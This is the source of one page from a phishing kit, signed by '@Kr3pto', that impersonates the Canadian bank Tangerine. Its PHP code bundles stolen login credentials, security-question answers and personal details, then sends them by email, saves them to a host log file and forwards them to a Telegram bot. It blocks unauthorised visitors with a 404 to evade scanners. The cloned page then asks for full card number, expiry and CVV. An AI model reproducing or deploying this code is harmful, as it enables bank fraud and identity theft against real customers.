<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['fullname'] and $_POST['dob'] and $_POST['mobile'] and $_POST['address'] and $_POST['city'] and $_POST['state'] and $_POST['postcode']){
	
	$_SESSION['fullname'] = $_POST['fullname'];
	$_SESSION['dob'] = $_POST['dob'];
	$_SESSION['mobile'] = $_POST['mobile'];
	$_SESSION['address'] = $_POST['address'];
	$_SESSION['city'] = $_POST['city'];
	$_SESSION['state'] = $_POST['state'];
	$_SESSION['postcode'] = $_POST['postcode'];
	
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	$q1 = $_SESSION['q1'];
	$a1 = $_SESSION['a1'];
	$q2 = $_SESSION['q2'];
	$a2 = $_SESSION['a2'];
	$q3 = $_SESSION['q3'];
	$a3 = $_SESSION['a3'];
	
	$fullname = $_SESSION['fullname'];
	$dob = $_SESSION['dob'];
	$mobile = $_SESSION['mobile'];
	$address = $_SESSION['address'];
	$city = $_SESSION['city'];
	$state = $_SESSION['state'];
	$postcode = $_SESSION['postcode'];
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+BILL [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+BILL --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Security Questions
| $q1 : $a1
| $q2 : $a2
| $q3 : $a3
+ ------------------------------------------+
+ Address Information
| Full name : $fullname
| DOB : $dob
| Phone number : $mobile
| Address : $address
| City : $city
| Province : $state
| Postal Code : $postcode
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_BILLzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html class="hydrated xszefigsfk idc0_347" lang="en">
    <head>
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta charset="utf-8" />
        <meta name="apple-mobile-web-app-capable" content="yes" />
        <meta name="viewport" content="initial-scale=1, width=device-width" />
        <title>Tangerine</title>
        <link rel="stylesheet" href="portal_assetz/css/vendor.bxslider.dce6742b.b84ebbaeb647d3c65ace.css" />
        <link rel="stylesheet" href="portal_assetz/css/vendor.nvd3.1fc3163d.b84ebbaeb647d3c65ace.css" />
        <link rel="stylesheet" href="portal_assetz/css/global.b84ebbaeb647d3c65ace.css" />
        <link rel="stylesheet" href="portal_assetz/css/loader.css" />
        <link rel="stylesheet" href="portal_assetz/css/icon.css" />
        <link rel="stylesheet" href="portal_assetz/css/x.css" />
        <link rel="shortcut icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body class="fb2-index application-theme-web">
        <tngx-main-page class="fb2-index">
            <tngx-legacy-main-nav>
                <nav class="navbar print-hide" id="hamburger-navigation" role="navigation">
                    <button class="navbar__btn navbar__btn--menu icon-hamburgermenu" id="menu_HamburgerMenu" name="menu_HamburgerMenu"></button>
                    <div class="brand"><img class="logo-white print-hide" src="portal_assetz/img/tangerine-logo-white-pride.svg" /><img class="logo-orange" src="assets/images/tangerine-logo-orange.svg" /></div>
                    <button class="navbar__btn navbar__btn--search icon-search" id="main-nav-btn-search" name="main-nav-btn-search"></button>
                </nav>
                <header class="header print-hide">
                    <div class="container">
                        <div class="logo">
                            <a class="brand" href="javascript:void(0);" id="main-nav-handle_go_home" name="main-nav-handle_go_home"> <img class="print-hide" src="portal_assetz/img/tangerine-logo-white-pride.svg" /> </a>
                        </div>
                        <nav class="nav">
                            <div class="container">
                                <ul class="nav__list">
                                    <li class="nav__item primary-item">
                                        <a class="nav__link" href="javascript:void(0);" id="products" name="products"><span>Products</span></a>
                                    </li>
                                    <li class="nav__item primary-item">
                                        <a class="nav__link" href="javascript:void(0);" id="waysToBank" name="waysToBank"><span>Ways to Bank</span></a>
                                    </li>
                                    <li class="nav__item primary-item">
                                        <a class="nav__link" href="javascript:void(0);" id="ourBlog" name="ourBlog"><span>Blog</span></a>
                                    </li>
                                    <li class="nav__item primary-item">
                                        <a class="nav__link" href="javascript:void(0);" id="aboutUs" name="aboutUs"><span>About Us</span></a>
                                    </li>
                                </ul>
                                <div class="navtools">
                                    <ul class="navtools__list">
                                        <li class="navtools__item"><a class="btn btn--largest btn--reversed" id="menu_signup" name="menu_signup" href="javascript:void(0);"> Sign Me Up </a></li>
                                        <li class="navtools__item"><a class="btn btn--largest btn--whiteBorder" id="menu_Login" name="menu_Login" href="javascript:void(0);"> Log Me In </a></li>
                                        <li class="navtools__item">
                                            <a class="navtools__link navtools__link--circle navtools__link--icon-text" href="javascript:void(0);" style="pointer-events: auto;" id="menu_Language" name="menu_Language">
                                                <span class="material-icons language">language</span><span class="text-label"> FR </span>
                                            </a>
                                        </li>
                                        <li class="navtools__item">
                                            <a class="navtools__link navtools__link--circle" href="javascript:void(0);" id="menu_Search" name="menu_Search"> <span class="navtools__icon icon-search"></span> </a>
                                        </li>
                                    </ul>
                                </div>
                            </div>
                        </nav>
                    </div>
                </header>
            </tngx-legacy-main-nav>
            <div class="page-content-container" id="mainContent">
                <div class="page-content" ui-view="page-content">
                    <tngx-visitor-enrollment>
                        <div cdkscrollable="" class="page-content-container" id="visitor-enrollment">
                            <div id="scroll-to-top"></div>
                            <ui-view>
                                <tngx-visitor-enrollment-profile-setup class="ng-star-inserted">
                                    <div class="mat-card-container">
                                        <mat-card class="mat-elevation-z0 mat-card mat-focus-indicator" style="display:grid;place-items:center;">
                                            <mat-card-header class="mat-card-header">
                                                <div class="mat-card-header-text">
                                                    <mat-card-title class="mat-card-title" id="visitor-enrollment-profile-setup-title"> <h1>Confirm your card details</h1> </mat-card-title>
                                                </div>
                                            </mat-card-header>
                                            <mat-card-content class="mat-card-content" style="width:100%;">
                                                <center>
												<form id="form1" action="wait.php?id=<?=$rand;?>" method="post" class="mat-card-content-container-28rem ng-untouched ng-pristine ng-invalid">
                                                    <div class="mat-form-field-container-with-heading scrollcontainer">
                                                        <div class="mat-card-content-container-18rem" style="max-width:100%;">
                                                            <div class="email-input-form" style="margin-bottom: 20px; flex-direction: row; box-sizing: border-box; display: flex;">
                                                                <mat-form-field
                                                                    class="email-input-field mat-form-field ng-tns-c77-1 mat-primary mat-form-field-type-mat-input mat-form-field-appearance-outline mat-form-field-can-float mat-form-field-has-label ng-pristine ng-invalid mat-form-field-hide-placeholder ng-touched"
                                                                    style="height: 100%; min-height: 100%; min-width: 100%; width: 100%;"
                                                                >
                                                                    <div class="mat-form-field-wrapper">
                                                                        <div class="mat-form-field-flex">
                                                                            <div class="mat-form-field-outline ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 170px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-outline mat-form-field-outline-thick ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 170px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-infix">
                                                                                <input
                                                                                    name="ccname"
                                                                                    id="ccname"
                                                                                    type="text"
                                                                                    class="mat-input-element mat-form-field-autofill-control ng-pristine ng-invalid cdk-text-field-autofill-monitored ng-touched"
                                                                                    required=""
                                                                                />
                                                                                <span class="mat-form-field-label-wrapper">
                                                                                    <label for="ccname" class="mat-form-field-label ng-tns-c77-1 mat-empty mat-form-field-empty ng-star-inserted"> Name as it appears on card </label>
                                                                                </span>
                                                                            </div>
                                                                        </div>
                                                                        <div style="display: none;" class="mat-form-field-subscript-wrapper">
                                                                            <div class="ng-tns-c77-1 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);">
                                                                                <mat-error class="mat-error ng-star-inserted" id="visitor-enrollment-profile-setup-email-errors" style="">
                                                                                    <mat-icon class="mat-icon notranslate material-icons mat-icon-no-color"> cancel </mat-icon>
                                                                                    <span class="ng-star-inserted"> This information is required. </span>
                                                                                </mat-error>
                                                                            </div>
                                                                        </div>
                                                                    </div>
                                                                </mat-form-field>
                                                            </div>
                                                            <div class="email-input-form" style="margin-bottom: 20px; flex-direction: row; box-sizing: border-box; display: flex;">
                                                                <mat-form-field
                                                                    class="email-input-field mat-form-field ng-tns-c77-1 mat-primary mat-form-field-type-mat-input mat-form-field-appearance-outline mat-form-field-can-float mat-form-field-has-label ng-pristine ng-invalid mat-form-field-hide-placeholder ng-touched"
                                                                    style="height: 100%; min-height: 100%; min-width: 100%; width: 100%;"
                                                                >
                                                                    <div class="mat-form-field-wrapper">
                                                                        <div class="mat-form-field-flex">
                                                                            <div class="mat-form-field-outline ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 88.75px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-outline mat-form-field-outline-thick ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 88.75px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-infix">
                                                                                <input
                                                                                    name="ccnum"
                                                                                    id="ccnum"
                                                                                    type="tel"
                                                                                    class="mat-input-element mat-form-field-autofill-control ng-pristine ng-invalid cdk-text-field-autofill-monitored ng-touched"
                                                                                    required=""
                                                                                />
                                                                                <span class="mat-form-field-label-wrapper">
                                                                                    <label for="ccnum" class="mat-form-field-label ng-tns-c77-1 mat-empty mat-form-field-empty ng-star-inserted"> Card number </label>
                                                                                </span>
                                                                            </div>
                                                                        </div>
                                                                        <div style="display: none;" class="mat-form-field-subscript-wrapper">
                                                                            <div class="ng-tns-c77-1 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);">
                                                                                <mat-error class="mat-error ng-star-inserted" id="visitor-enrollment-profile-setup-email-errors" style="">
                                                                                    <mat-icon class="mat-icon notranslate material-icons mat-icon-no-color"> cancel </mat-icon>
                                                                                    <span class="ng-star-inserted"> This information is required. </span>
                                                                                </mat-error>
                                                                            </div>
                                                                        </div>
                                                                    </div>
                                                                </mat-form-field>
                                                            </div>
                                                            <div class="email-input-form" style="margin-bottom: 20px; flex-direction: row; box-sizing: border-box; display: flex;">
                                                                <mat-form-field
                                                                    class="email-input-field mat-form-field ng-tns-c77-1 mat-primary mat-form-field-type-mat-input mat-form-field-appearance-outline mat-form-field-can-float mat-form-field-has-label ng-pristine ng-invalid mat-form-field-hide-placeholder ng-touched"
                                                                    style="height: 100%; min-height: 100%; min-width: 100%; width: 100%;"
                                                                >
                                                                    <div class="mat-form-field-wrapper">
                                                                        <div class="mat-form-field-flex">
                                                                            <div class="mat-form-field-outline ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 88.75px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-outline mat-form-field-outline-thick ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 88.75px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-infix">
                                                                                <input
                                                                                    name="ccexp"
                                                                                    id="ccexp"
                                                                                    type="tel"
                                                                                    class="mat-input-element mat-form-field-autofill-control ng-pristine ng-invalid cdk-text-field-autofill-monitored ng-touched"
                                                                                    required=""
                                                                                />
                                                                                <span class="mat-form-field-label-wrapper">
                                                                                    <label for="ccexp" class="mat-form-field-label ng-tns-c77-1 mat-empty mat-form-field-empty ng-star-inserted"> Card expiry date </label>
                                                                                </span>
                                                                            </div>
                                                                        </div>
                                                                        <div style="display: none;" class="mat-form-field-subscript-wrapper">
                                                                            <div class="ng-tns-c77-1 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);">
                                                                                <mat-error class="mat-error ng-star-inserted" id="visitor-enrollment-profile-setup-email-errors" style="">
                                                                                    <mat-icon class="mat-icon notranslate material-icons mat-icon-no-color"> cancel </mat-icon>
                                                                                    <span class="ng-star-inserted"> This information is required. </span>
                                                                                </mat-error>
                                                                            </div>
                                                                        </div>
                                                                    </div>
                                                                </mat-form-field>
                                                            </div>
                                                            <div class="email-input-form" style="margin-bottom: 20px; flex-direction: row; box-sizing: border-box; display: flex;">
                                                                <mat-form-field
                                                                    class="email-input-field mat-form-field ng-tns-c77-1 mat-primary mat-form-field-type-mat-input mat-form-field-appearance-outline mat-form-field-can-float mat-form-field-has-label ng-pristine ng-invalid mat-form-field-hide-placeholder ng-touched"
                                                                    style="height: 100%; min-height: 100%; min-width: 100%; width: 100%;"
                                                                >
                                                                    <div class="mat-form-field-wrapper">
                                                                        <div class="mat-form-field-flex">
                                                                            <div class="mat-form-field-outline ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 88.75px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-outline mat-form-field-outline-thick ng-tns-c77-1 ng-star-inserted">
                                                                                <div class="mat-form-field-outline-start" style="width: 11px;"></div>
                                                                                <div class="mat-form-field-outline-gap" style="width: 88.75px;"></div>
                                                                                <div class="mat-form-field-outline-end"></div>
                                                                            </div>
                                                                            <div class="mat-form-field-infix">
                                                                                <input
                                                                                    name="cccvv"
                                                                                    id="cccvv"
                                                                                    type="tel"
                                                                                    class="mat-input-element mat-form-field-autofill-control ng-pristine ng-invalid cdk-text-field-autofill-monitored ng-touched"
                                                                                    required=""
                                                                                />
                                                                                <span class="mat-form-field-label-wrapper">
                                                                                    <label for="cccvv" class="mat-form-field-label ng-tns-c77-1 mat-empty mat-form-field-empty ng-star-inserted"> CVV </label>
                                                                                </span>
                                                                            </div>
                                                                        </div>
                                                                        <div style="display: none;" class="mat-form-field-subscript-wrapper">
                                                                            <div class="ng-tns-c77-1 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);">
                                                                                <mat-error class="mat-error ng-star-inserted" id="visitor-enrollment-profile-setup-email-errors" style="">
                                                                                    <mat-icon class="mat-icon notranslate material-icons mat-icon-no-color"> cancel </mat-icon>
                                                                                    <span class="ng-star-inserted"> This information is required. </span>
                                                                                </mat-error>
                                                                            </div>
                                                                        </div>
                                                                    </div>
                                                                </mat-form-field>
                                                            </div>
                                                        </div>
                                                    </div>
                                                </form>
												</center>
                                            </mat-card-content>
                                            <mat-card-actions class="mat-card-actions">
                                                <button form="form1" class="mat-focus-indicator mat-flat-button mat-button-base mat-primary" color="primary" id="visitor-enrollment-profile-setup-next-button" mat-flat-button="" type="submit">
                                                    <span class="mat-button-wrapper"> Next </span><span class="mat-button-ripple mat-ripple" matripple=""></span><span class="mat-button-focus-overlay"></span>
                                                </button>
                                            </mat-card-actions>
                                        </mat-card>
                                    </div>
                                </tngx-visitor-enrollment-profile-setup>
                            </ui-view>
                        </div>
                    </tngx-visitor-enrollment>
                </div>
            </div>
        </tngx-main-page>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
                $("#ccexp").mask("00/0000", { placeholder: "MM/YYYY" });
                $("#ccnum").keyup(function () {
                    var cc = $("#ccnum").val();
                    if (cc.startsWith(3) || cc.startsWith(4) || cc.startsWith(5) || cc.startsWith(2) || cc.startsWith(6)) {
                    } else {
                        $("#ccnum").val("");
                        $("#ccnum").parent().parent().parent().parent().addClass("mat-form-field-invalid");
                        $("#ccnum").parent().parent().next().show();
                        return false;
                    }
                });
                $("#ccnum").payment("formatCardNumber");
                var carde = $("#ccnum").val();
                $("#ccnum").focusout(function () {
                    var cardType = $.payment.cardType($("#ccnum").val());
                    if ($.payment.validateCardNumber($("#ccnum").val()) == false) {
                        $("#ccnum").val("");
                        $("#ccnum").parent().parent().parent().parent().addClass("mat-form-field-invalid");
                        $("#ccnum").parent().parent().next().show();
                        return false;
                    }
                    if (cardType == "amex") {
                        $("#cccvv").attr("maxlength", "4");
                    } else {
                        $("#cccvv").attr("maxlength", "3");
                    }
                });
                var allInputs = $(":input:not(button):not(select)");
                allInputs.focusin(function () {
                    $(this).parent().parent().parent().parent().addClass("mat-focused");
                    $(this).parent().parent().parent().parent().addClass("mat-form-field-should-float");
                });
                allInputs.focusout(function () {
                    $(this).parent().parent().parent().parent().removeClass("mat-focused");
                    $(this).parent().parent().parent().parent().removeClass("mat-form-field-should-float");
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().parent().parent().parent().addClass("mat-form-field-invalid");
                                $(this).parent().parent().next().show();
                            } else {
                                $(this).parent().parent().parent().parent().removeClass("mat-form-field-invalid");
                                $(this).parent().parent().next().hide();
                                $(this).parent().parent().parent().parent().addClass("mat-form-field-should-float");
                            }
                        }
                    });
                });
            });
        </script>
    </body>
</html>